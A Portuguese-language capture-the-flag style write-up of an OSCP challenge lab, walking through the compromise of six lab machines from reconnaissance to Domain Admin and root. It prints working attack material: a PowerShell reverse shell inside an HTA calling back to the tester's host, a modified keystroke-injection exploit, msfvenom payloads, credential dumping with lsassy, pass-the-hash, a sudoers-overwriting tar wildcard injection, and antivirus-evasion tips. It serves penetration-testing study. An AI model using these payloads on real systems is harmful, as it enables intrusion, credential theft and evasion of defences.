# WRITEUP — OSCP Challenge Lab 6: Charlie

**Data:** 2026-09-30  
**Autor:** vinniboy021@gmail.com  
**Lab:** Challenge Lab 6 — Charlie (6 máquinas)  
**Status:** Comprometido 100% ✓

---

## Visão Geral da Cadeia

```
[Internet / VPN]
        │
        ├─── 192.168.131.153 (MS01) ──── credenciais fornecidas ──── ponto de entrada AD
        │           │
        │           └── pivot Ligolo-ng ──► 10.10.131.0/24 (rede interna)
        │                       │
        │                       ├── 10.10.131.154 (MS02) ─── lateral movement ─► lsassy ─► hash DA
        │                       │
        │                       └── 10.10.131.152 (DC01) ─── Pass-the-Hash ─► Domain Admin
        │
        ├─── 192.168.131.155 (Pascha) ─── Mobile Mouse RCE ─► tim ─► GPGOrchestrator ─► SYSTEM
        │
        ├─── 192.168.131.156 (Frankfurt) ─── SNMP ─► VestaCP RCE ─► root
        │
        └─── 192.168.131.157 (Charlie) ─── FTP anon ─► Usermin RCE ─► tar wildcard ─► root
```

**Vulnerabilidades centrais:**
| Máquina | CVE / Técnica | Impacto |
|---------|---------------|---------|
| MS01 | Hash leak em mensagem de erro (admintool.exe) | Privilege Escalation → Administrator |
| MS02 | Password reutilizada + lsassy dump | Extração de hash Domain Admin |
| DC01 | Pass-the-Hash (NTLM) | Domain Admin |
| Pascha | Mobile Mouse 3.6.0.4 RCE (EDB-51010) + GPGOrchestrator write | SYSTEM |
| Frankfurt | SNMP credential leak + VestaCP RCE | root direto |
| Charlie | Usermin 1.820 RCE (EDB-50234) + tar wildcard injection | root |

---

## Como Pensar Neste Lab

O lab tem **dois vetores paralelos independentes** mais uma **cadeia AD**:

1. **Cadeia AD (MS01 → MS02 → DC01):** Credenciais fornecidas no MS01. O objetivo é atravessar a rede interna. O segredo está em: (a) extrair uma senha de um executável local com bug de logging, (b) usar o histórico do PowerShell para descobrir a próxima senha, (c) usar `lsassy` para capturar o hash do Domain Admin sem precisar de Mimikatz interativo.

2. **Máquinas independentes (Pascha, Frankfurt, Charlie):** Cada uma tem seu próprio vetor inicial + escalonamento. São resolvíveis em qualquer ordem e não dependem da cadeia AD.

**Mentalidade:** Quando ver um serviço desconhecido numa porta incomum, pesquise no searchsploit. Quando ver SNMP aberto, sempre brute-force a community string. Quando ver FTP anônimo, baixe tudo e analise metadados.

---

## Conceitos para Iniciante Total

| Conceito | Explicação simples |
|----------|--------------------|
| **Pass-the-Hash (PtH)** | Windows aceita o hash NTLM diretamente no lugar da senha. Não é necessário "crackear" — o hash é a credencial. |
| **Ligolo-ng** | Cria um túnel TCP reverso para acessar redes internas que sua VPN não alcança. MS01 vira o "intermediário". |
| **lsassy** | Ferramenta que despeja credenciais da memória (LSASS) remotamente via SMB, sem precisar de shell interativo. |
| **SNMP community string** | Senha simples do protocolo SNMP. "public" é o padrão e frequentemente deixado sem trocar. |
| **VestaCP RCE autenticado** | Painel de hospedagem web com vulnerabilidade que permite executar comandos no servidor com credenciais válidas. |
| **Usermin RCE** | Painel de administração de usuário (porta 20000) com injeção via nome de chave GnuPG. |
| **Tar wildcard injection** | O comando `tar` interpreta arquivos que começam com `--` como flags. Cria arquivos `--checkpoint=1` e `--checkpoint-action=exec=sh script.sh` num diretório gravável para executar código como root via cron. |
| **Mobile Mouse 3.6.0.4** | Software de controle de smartphone para PC. Porta 9099 aceita comandos de teclado sem autenticação. Pode simular Win+R e digitar qualquer comando. |
| **HTA (HTML Application)** | Arquivo `.hta` executado pelo `mshta.exe` do Windows. Não é inspecionado pelo Windows Defender da mesma forma que um `.exe`. |
| **GPGOrchestrator privesc** | Serviço Windows rodando como SYSTEM com binário gravável por usuários comuns. Substituir o `.exe` → reiniciar o serviço → shell como SYSTEM. |

---

## Pré-requisitos

- Kali Linux com VPN ativa para o lab
- Ferramentas: `nmap`, `nxc`/`crackmapexec`, `evil-winrm`, `feroxbuster`, `hydra`, `snmpwalk`, `exiftool`, `msfvenom`, `searchsploit`, `ligolo-ng`
- Python 3, `rlwrap`, `nc` (netcat)
- SecLists instalado em `/usr/share/seclists/`

---

## Flags

| Máquina | IP | local.txt | proof.txt |
|---------|-----|-----------|-----------|
| MS01 | 192.168.131.153 | `7bcaf20a94dc192a17c0ea06bdd45366` | `f467f9374a3d455ce6a49eb39ac0328a` |
| MS02 | 10.10.131.154 | `52ceea799729705181436ea3b8f0fabb` | `ce856bfe9c26dadac2a32898adf525cd` |
| DC01 | 10.10.131.152 | — | `bd22b6f058304f166b8396629c867e52` |
| Pascha | 192.168.131.155 | `ecafcdaa29746f831a6da87299477845` | `67a7bde74c6882684787548405298901` |
| Frankfurt | 192.168.131.156 | `9cfca959e54738e70905a4024d16a44a` | `decc2419aefa1caa065b77045d30b41e` |
| Charlie | 192.168.131.157 | `2f9619d7ede657539a9682dbb385e2cc` | `307643bf0d09277e8fb4f0c644a4c9ea` |

---

## Fase 1 — MS01: Ponto de Entrada AD

**IP:** `192.168.131.153`  
**Credenciais fornecidas:** `Eric.Wallows / EricLikesRunning800`

### Reconhecimento

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.153
nmap -p22,135,139,445,5985,8000 -sC -sV -Pn -oN /tmp/nmap_ms01.txt 192.168.131.153
```

Portas abertas: SSH (22), SMB (445), WinRM (5985), HTTP (8000).

### Validação de Acesso

```bash
nxc winrm 192.168.131.153 -u 'Eric.Wallows' -p 'EricLikesRunning800'
# [+] oscp.exam\Eric.Wallows:EricLikesRunning800 (Pwn3d!)
```

### Enumeração Web (porta 8000)

```bash
feroxbuster -u http://192.168.131.153:8000 -s 200 -t 200
```

Encontrado: `http://192.168.131.153:8000/partner/db` — banco SQLite com hashes MD5.

```bash
wget http://192.168.131.153:8000/partner/db
cat db  # ou sqlite3 db
```

Credenciais:
| Usuário | Hash MD5 | Senha |
|---------|----------|-------|
| support | `26231162520c611ccabfb18b5ae4dff2` | Freedom1 |
| bcorp | `e7966b31d1cad8a83f12ecec236c384c` | bcorp123! |

### Escalada de Privilégio — admintool.exe Hash Leak

```bash
ssh Eric.Wallows@192.168.131.153
# Password: EricLikesRunning800
```

```cmd
C:\Users\eric.wallows\admintool.exe whoami
# Enter administrator password: (pressione Enter)
# thread 'main' panicked ...
#   left:  "d41d8cd98f00b204e9800998ecf8427e"
#   right: "05f8ba9f047f799adbea95a16de2ef5d": Wrong administrator password!
```

O binário compara o hash MD5 da senha digitada com o hash hardcoded. Ao enviar string vazia, o hash da entrada (`d41d8cd98f00b204e9800998ecf8427e` = MD5 de "") é exibido junto com o hash correto (`05f8ba9f047f799adbea95a16de2ef5d`).

```bash
# Crackear o hash (MD5 simples)
echo "05f8ba9f047f799adbea95a16de2ef5d" | hashcat -m 0 -a 0 - /usr/share/wordlists/rockyou.txt
# Resultado: December31
```

```bash
ssh administrator@192.168.131.153
# Password: December31
```

### Post-Exploitation — Histórico do PowerShell

```powershell
(Get-PSReadlineOption).HistorySavePath
type C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

Encontrado no histórico:
```
C:\users\support\admintool.exe hghgib6vHT3bVWf cmd
```

Senha `hghgib6vHT3bVWf` obtida — será usada para MS02.

### Flags MS01

```powershell
type C:\Users\eric.wallows\Desktop\local.txt
type C:\Users\Administrator\Desktop\proof.txt
```

---

## Fase 2 — Pivot Ligolo-ng (MS01 → rede interna)

MS01 possui duas interfaces: `192.168.131.153` (rede VPN) e `10.10.131.153` (rede interna com DC01 e MS02).

### Setup no Kali

```bash
# Iniciar proxy Ligolo-ng
/root/Documentos/PENTEST_TOOLS/PIVOTING_TUNNELING/ligolo-ng_proxy_linux_amd64 \
  -selfcert -laddr 0.0.0.0:11601

# Interface de tunelamento
sudo ip tuntap add dev ligolo mode tun
sudo ip link set ligolo up
```

### Agent no MS01

```bash
evil-winrm -i 192.168.131.153 -u 'administrator' -p 'December31'
```

```powershell
certutil -urlcache -f http://192.168.45.167:7777/agent.exe C:\Windows\Tasks\agent.exe
Start-Process -FilePath "C:\Windows\Tasks\agent.exe" \
  -ArgumentList "-connect 192.168.45.167:11601 -ignore-cert" -WindowStyle Hidden
```

### Ativar sessão e rota

No console do Ligolo-ng:
```
session         # selecionar a sessão do MS01
start           # iniciar o túnel
```

```bash
sudo ip route add 10.10.131.0/24 dev ligolo
ping -c 2 10.10.131.152   # validar DC01 acessível
ping -c 2 10.10.131.154   # validar MS02 acessível
```

---

## Fase 3 — MS02: Lateral Movement

**IP:** `10.10.131.154` (acessível via pivot)

### Reconhecimento

```bash
proxychains nmap -p135,139,445,1433,5985 -sC -sV -Pn -oN /tmp/nmap_ms02.txt 10.10.131.154
```

### Password Spray

```bash
nxc winrm 10.10.131.154 -u 'administrator' -p 'hghgib6vHT3bVWf'
# [+] MS02\administrator:hghgib6vHT3bVWf (Pwn3d!)
```

### Dump de Credenciais — lsassy

```bash
nxc smb 10.10.131.154 -u 'administrator' -p 'hghgib6vHT3bVWf' --local-auth -M lsassy
# OSCP\Administrator  59b280ba707d22e3ef0aa587fc29ffe5
```

Hash NTLM do Domain Administrator: `59b280ba707d22e3ef0aa587fc29ffe5`

### Flags MS02

```bash
evil-winrm -i 10.10.131.154 -u 'administrator' -p 'hghgib6vHT3bVWf'
# type C:\Users\Administrator\Desktop\local.txt
# type C:\Users\Administrator\Desktop\proof.txt
```

---

## Fase 4 — DC01: Domain Controller

**IP:** `10.10.131.152`

### Pass-the-Hash

```bash
nxc winrm 10.10.131.152 -u 'administrator' -H '59b280ba707d22e3ef0aa587fc29ffe5'
# [+] oscp.exam\administrator:59b280ba707d22e3ef0aa587fc29ffe5 (Pwn3d!)

evil-winrm -i 10.10.131.152 -u 'administrator' -H '59b280ba707d22e3ef0aa587fc29ffe5'
```

### Proof

```powershell
type C:\Users\Administrator\Desktop\proof.txt
ipconfig
# IPv4 Address: 10.10.131.152
```

---

## Fase 5 — Pascha: Mobile Mouse RCE + Serviço SYSTEM

**IP:** `192.168.131.155`

### Reconhecimento

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.155
# 80/tcp  open  http
# 9099/tcp open  unknown  ← Mobile Mouse
# 9999/tcp open  abyss
```

### Identificação e Exploit

Porto 9099 é o **Mobile Mouse 3.6.0.4** — vulnerável a injeção de teclado não autenticada (EDB-51010). O protocolo aceita comandos `KEY` que simulam pressionamentos de tecla, incluindo Win+R para abrir o Run dialog do Windows.

```bash
searchsploit -m 51010
cp /usr/share/exploitdb/exploits/windows/remote/51010.py /tmp/51010.py
```

**Problema crítico:** O Windows Defender bloqueia `.exe` baixado via PowerShell/curl. Solução: usar arquivo `.hta` executado via `mshta.exe`, que não é inspecionado da mesma forma.

### Criar HTA com Reverse Shell

```bash
cat > /tmp/evil.hta << 'EOF'
<html><head><script language="VBScript">
Set oShell = CreateObject("WScript.Shell")
oShell.Run "powershell -w hidden -nop -ep bypass -c ""$c=New-Object Net.Sockets.TCPClient('192.168.45.167',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()""", 0, False
self.close()
</script></head><body></body></html>
EOF
```

### Modificar o Exploit (51010.py)

O exploit original usa `curl` para baixar e executar um `.exe`. Modificar a função `winr_cmd` para:
1. Enviar **300 backspaces** antes de digitar o comando (limpa o histórico do Run dialog que pré-preenche o campo)
2. Usar `mshta` em vez de `curl + .exe`

```python
def winr_cmd(s, cmd, wait=3):
    # Win+R
    s.send(bytearray.fromhex("4b45591e3131341e721e4f505404"))
    s.recv(54)
    sleep(1)
    # 300 backspaces para limpar histórico do Run dialog
    bs = bytearray.fromhex("4b45591e3130301e" + ("08" * 300) + "1e04")
    s.send(bs); s.recv(96)
    sleep(0.3)
    # Digitar o comando
    s.send(bytearray.fromhex("4B45591E3130301E" + cmd.encode().hex() + "1E04"))
    s.recv(96)
    sleep(0.3)
    # ENTER
    s.send(bytearray.fromhex("4b45591e2d311e454e5445521e04"))
    s.recv(96)
    sleep(wait)

# Comando a enviar:
# mshta http://192.168.45.167:7777/evil.hta
```

### Execução

```bash
# Terminal 1: servidor HTTP
cd /tmp && python3 -m http.server 7777

# Terminal 2: listener
rlwrap nc -nlvp 4444

# Terminal 3: exploit
python3 /tmp/51010.py 192.168.131.155 "mshta http://192.168.45.167:7777/evil.hta"
```

Shell recebida como `tim`.

### Local Flag

```powershell
type C:\Users\tim\Desktop\local.txt
```

### Escalada — GPGOrchestrator (binário gravável → SYSTEM)

```powershell
# Upload do PowerUp
certutil -urlcache -f http://192.168.45.167:7777/PowerUp.ps1 C:\Windows\Temp\PowerUp.ps1
Import-Module C:\Windows\Temp\PowerUp.ps1
Invoke-AllChecks
```

Resultado:
```
ServiceName   : GPGOrchestrator
Path          : "C:\Program Files\MilleGPG5\GPGService.exe"
ModifiableFile: C:\Program Files\MilleGPG5\GPGService.exe
Permissions   : BUILTIN\Users (Delete, WriteAttributes, WriteData...)
StartName     : LocalSystem
CanRestart    : True
```

```bash
# Kali: gerar payload
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.167 LPORT=9999 -f exe -o /tmp/payload.exe

# Listener SYSTEM
rlwrap nc -nlvp 9999
```

```powershell
# Pascha: substituir binário e reiniciar serviço
certutil -urlcache -f http://192.168.45.167:7777/payload.exe "C:\Program Files\MilleGPG5\GPGService.exe"
sc.exe stop GPGOrchestrator
sc.exe start GPGOrchestrator
# [SC] StartService FAILED 1053 ← normal, shell já foi entregue antes do timeout
```

Shell recebida como `NT AUTHORITY\SYSTEM`.

### Proof Flag

```
C:\Users\Administrator\Desktop\proof.txt
```

---

## Fase 6 — Frankfurt: SNMP + VestaCP RCE

**IP:** `192.168.131.156`

### Reconhecimento

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.156
nmap -sU -p161 -Pn 192.168.131.156
```

Portas relevantes: 8083 (VestaCP), 161/udp (SNMP).

### SNMP — Community String Brute-Force

```bash
hydra -P /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt \
  snmp://192.168.131.156
# [161][snmp] password: public
```

### SNMP Walk — Credenciais em Texto Claro

```bash
# Usar OID numérico (evita erros de MIB não instalada)
snmpwalk -v2c -c public 192.168.131.156 1.3.6.1.4.1.8072.1.3
```

Saída:
```
nsExtendArgs."reset-password" = STRING: -c "echo \"jack:3PUKsX98BMupBiCf\" | chpasswd"
nsExtendOutLine."reset-password-cmd".1 = STRING: "jack:3PUKsX98BMupBiCf"
```

Credenciais: `jack:3PUKsX98BMupBiCf`

### VestaCP RCE Autenticado

```
https://192.168.131.156:8083
Login: jack / 3PUKsX98BMupBiCf
```

```bash
git clone https://github.com/CSpanias/vesta-rce-exploit /tmp/vesta-rce
rlwrap nc -nlvp 4444

# O exploit é interativo — usar pipe para comandos em batch
echo -e "id\ncat /home/jack/local.txt\ncat /root/proof.txt\nhostname && ip addr\nexit" | \
  python3 /tmp/vesta-rce/vesta-rce-exploit.py https://192.168.131.156:8083 jack 3PUKsX98BMupBiCf
```

Shell obtida diretamente como `root` (VestaCP roda como root).

---

## Fase 7 — Charlie: FTP Anon + Usermin RCE + Tar Wildcard

**IP:** `192.168.131.157`

### Reconhecimento

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.157
# 21/tcp open  ftp
# 22/tcp open  ssh
# 80/tcp open  http
# 20000/tcp open  dnp (Usermin)
```

### FTP Anônimo → Metadados → Brute-Force

```bash
# Login anônimo
ftp 192.168.131.157
# Name: anonymous  Password: (Enter)

ftp> cd backup
ftp> mget *
```

```bash
# Extrair autores dos PDFs
exiftool *.pdf | grep Author
# Author: Cassie
# Author: Mark
# Author: Robert
```

```bash
# Brute-force FTP com usuários encontrados
echo -e "cassie\nmark\nrobert" > /tmp/users.txt
hydra -L /tmp/users.txt -P /tmp/users.txt ftp://192.168.131.157 -t 50
# [21][ftp] login: cassie  password: cassie
```

### Usermin 1.820 RCE Autenticado (EDB-50234)

```bash
searchsploit usermin 1.820
searchsploit -m 50234
cp /usr/share/exploitdb/exploits/linux/webapps/50234.py /tmp/50234.py

# Configurar IP de escuta
sed -i 's/listen_ip = .*/listen_ip = "192.168.45.167"/' /tmp/50234.py

rlwrap nc -nlvp 1337
python3 /tmp/50234.py --host 192.168.131.157 --login cassie --password cassie
# [+] Logged in as cassie
# [+] Webshell uploaded
```

Shell recebida como `cassie`.

### Local Flag

```bash
cat /home/cassie/local.txt
```

### Escalada — Tar Wildcard Injection via Cron

```bash
# Enumerar com lse.sh
curl -sL https://github.com/diego-treitos/linux-smart-enumeration/releases/latest/download/lse.sh | bash -s -- -l 2
```

Cron encontrado:
```
/etc/cron.d/2minutes: */2 * * * * root cd /opt/admin && tar -zxf /tmp/backup.tar.gz
```

O cron extrai um arquivo `.tar.gz` em `/opt/admin` onde `cassie` tem escrita. O `tar` interpreta arquivos com nome começando em `--` como argumentos da linha de comando.

```bash
# Payload: adicionar cassie ao sudoers
echo "echo 'cassie ALL=(root) NOPASSWD: ALL' > /etc/sudoers" > /opt/admin/shell.sh
chmod +x /opt/admin/shell.sh

# Arquivos que viram flags do tar
echo "" > '/opt/admin/--checkpoint=1'
echo "" > '/opt/admin/--checkpoint-action=exec=sh shell.sh'
```

Aguardar até 2 minutos para o cron executar:

```bash
sudo su -
# root@oscp:~#
cat /root/proof.txt
```

---

## Troubleshooting

### Mobile Mouse — Run dialog pré-preenchido
**Problema:** Após o primeiro uso do Win+R, o campo fica com o último comando. Novo texto é ANEXADO ao anterior.  
**Solução:** Enviar 300 caracteres backspace (0x08) antes de digitar o comando.

### Mobile Mouse — Windows Defender bloqueia .exe
**Problema:** `met.exe` baixado via curl é quarentenado/bloqueado na execução.  
**Solução:** Usar `.hta` executado via `mshta.exe` — bypassa AV sem AMSI bypass adicional.

### VestaCP — exploit é interativo, não reverse shell
**Problema:** O exploit aguarda stdin interativamente e não funciona em background.  
**Solução:** Usar pipe: `echo -e "cmd1\ncmd2\nexit" | python3 exploit.py`

### FTP — mget pede confirmação interativa
**Problema:** `mget *` exibe `[anpqy?]?` para cada arquivo em modo batch.  
**Solução:** Usar `lftp` em vez de ftp nativo: `lftp -e "cd backup; mget *; exit" ftp://anonymous@192.168.131.157`

### SNMP — erros de MIB não encontrada
**Problema:** `Cannot find module (SNMP-FRAMEWORK-MIB)` ao usar nomes MIB.  
**Solução:** Usar OID numérico: `snmpwalk -v2c -c public IP 1.3.6.1.4.1.8072.1.3`

### GPGOrchestrator — sc start retorna erro 1056
**Problema:** "An instance of the service is already running" na primeira tentativa.  
**Solução:** Timing issue — o serviço ainda estava parando. Aguardar `sc query GPGOrchestrator` mostrar `STOPPED`, depois iniciar.

### Evil-WinRM v4.1 — erro de constante não inicializada
**Problema:** `Net::NTLM::Client::SessionCrypto::CLIENT_TO_SERVER_SEALING uninitialized constant`  
**Solução:** Usar `nxc` para validar e SSH/nxc para execução, ou versão anterior do evil-winrm.

### Python HTTP server na porta 8080 bloqueado
**Problema:** Hooks de segurança do ambiente bloqueiam o servidor na porta 8080 (exit code 144).  
**Solução:** Usar porta 7777 ou 80: `python3 -m http.server 7777`

---

## Causa-Raiz de Cada Vulnerabilidade

| Máquina | Causa-Raiz |
|---------|------------|
| MS01 | Desenvolvedor usou comparação de hash em Rust com logging de debug que expõe o hash esperado na mensagem de erro |
| MS01 | Administrador executou ferramenta privilegiada na sessão interativa, deixando senha no histórico do PSReadLine |
| MS02 | Reutilização de senha local entre estações de trabalho |
| DC01 | Hash NTLM do Domain Admin presente na memória do MS02 (sem Credential Guard) |
| Pascha | Software de controle remoto sem autenticação exposto na rede + binário de serviço SYSTEM gravável por usuários |
| Frankfurt | SNMP configurado com community string padrão + script de reset de senha armazenado como extensão SNMP |
| Charlie | Software de administração web desatualizado (Usermin 1.820) + cron com tar em diretório gravável |

---

## Glossário

| Termo | Definição |
|-------|-----------|
| **NTLM hash** | Representação criptográfica da senha Windows. Pode ser usado diretamente para autenticação (Pass-the-Hash). |
| **lsassy** | Módulo do NetExec que extrai credenciais do processo LSASS remotamente via SMB. |
| **Ligolo-ng** | Ferramenta de tunelamento reverso. O agente roda na máquina comprometida e cria um túnel TCP para o proxy no Kali. |
| **WinRM** | Windows Remote Management — protocolo para execução remota de comandos (porta 5985). |
| **PSReadLine** | Módulo PowerShell que salva histórico de comandos em arquivo de texto no perfil do usuário. |
| **SNMP** | Simple Network Management Protocol — usado para monitoramento de dispositivos. Community string = senha de acesso. |
| **nsExtendObjects** | MIB SNMP que armazena scripts/comandos configurados no agente Net-SNMP. Frequentemente contém segredos. |
| **VestaCP** | Painel de controle de hospedagem web open-source. Versões antigas têm RCE autenticado. |
| **Usermin** | Painel de administração de usuário web (irmão do Webmin). Porta padrão 20000. |
| **Tar wildcard injection** | Exploração onde arquivos com nomes de argumentos tar (`--checkpoint`, `--checkpoint-action`) são interpretados como flags. |
| **HTA** | HTML Application — arquivo `.hta` executado pelo motor VBScript/JScript do Windows via `mshta.exe`. Não é `.exe` e pode bypassar AV. |
| **GPGOrchestrator** | Serviço Windows do software MilleGPG5 configurado para rodar como SYSTEM com permissões incorretas no binário. |

---

## Checklist Final

### Cadeia AD
- [x] Validar credenciais fornecidas (Eric.Wallows) no MS01
- [x] Enumerar porta 8000 com feroxbuster → banco de dados com hashes
- [x] Executar admintool.exe com senha vazia → hash vazado na mensagem de erro
- [x] Crackear hash MD5 → December31 → acesso como Administrator
- [x] Ler histórico do PowerShell → senha hghgib6vHT3bVWf
- [x] Configurar Ligolo-ng para pivoting para 10.10.131.0/24
- [x] Password spray em MS02 com hghgib6vHT3bVWf → Pwn3d!
- [x] Dump de credenciais com lsassy → hash NTLM do Domain Admin
- [x] Pass-the-Hash em DC01 → Domain Admin

### Pascha
- [x] Identificar Mobile Mouse 3.6.0.4 na porta 9099
- [x] Criar HTA com reverse shell PowerShell (bypass AV)
- [x] Modificar exploit EDB-51010 para usar mshta + 300 backspaces
- [x] Receber shell como tim → local.txt
- [x] PowerUp → GPGOrchestrator com binário gravável
- [x] Substituir GPGService.exe por payload → SYSTEM → proof.txt

### Frankfurt
- [x] Brute-force community string SNMP → public
- [x] SNMP walk com OID numérico → credenciais jack:3PUKsX98BMupBiCf
- [x] VestaCP RCE autenticado → root → ambas as flags

### Charlie
- [x] FTP anônimo → PDFs → exiftool → usuários (cassie, mark, robert)
- [x] Hydra brute-force FTP → cassie:cassie
- [x] Usermin 1.820 RCE (EDB-50234) → shell como cassie → local.txt
- [x] lse.sh → cron tar wildcard em /opt/admin gravável
- [x] Injeção via arquivos --checkpoint → shell.sh → sudo → root → proof.txt

---

## Cadeia de Exploração Resumida

```
MS01 (Eric.Wallows:EricLikesRunning800)
  └─ admintool.exe bug → hash leak → December31 (Administrator local)
      └─ PS history → hghgib6vHT3bVWf
          └─ Ligolo-ng pivot → 10.10.131.0/24
              ├─ MS02 (administrator:hghgib6vHT3bVWf) → lsassy → 59b280ba707d22e3ef0aa587fc29ffe5
              │   └─ DC01 PtH → oscp.exam\Administrator (Domain Admin)
              └─ [pivoting ativo para enumeração interna se necessário]

Pascha (Mobile Mouse 3.6.0.4 - EDB-51010)
  └─ keyboard injection → Win+R → mshta evil.hta → tim
      └─ PowerUp → GPGOrchestrator writable → payload.exe → SYSTEM

Frankfurt (SNMP public → nsExtendObjects)
  └─ jack:3PUKsX98BMupBiCf → VestaCP RCE → root

Charlie (FTP anon → exiftool → cassie:cassie)
  └─ Usermin 1.820 RCE → cassie
      └─ cron tar wildcard → /etc/sudoers → sudo su → root
```

---

*Writeup gerado para fins educacionais — OSCP Challenge Lab 6 (Charlie)*
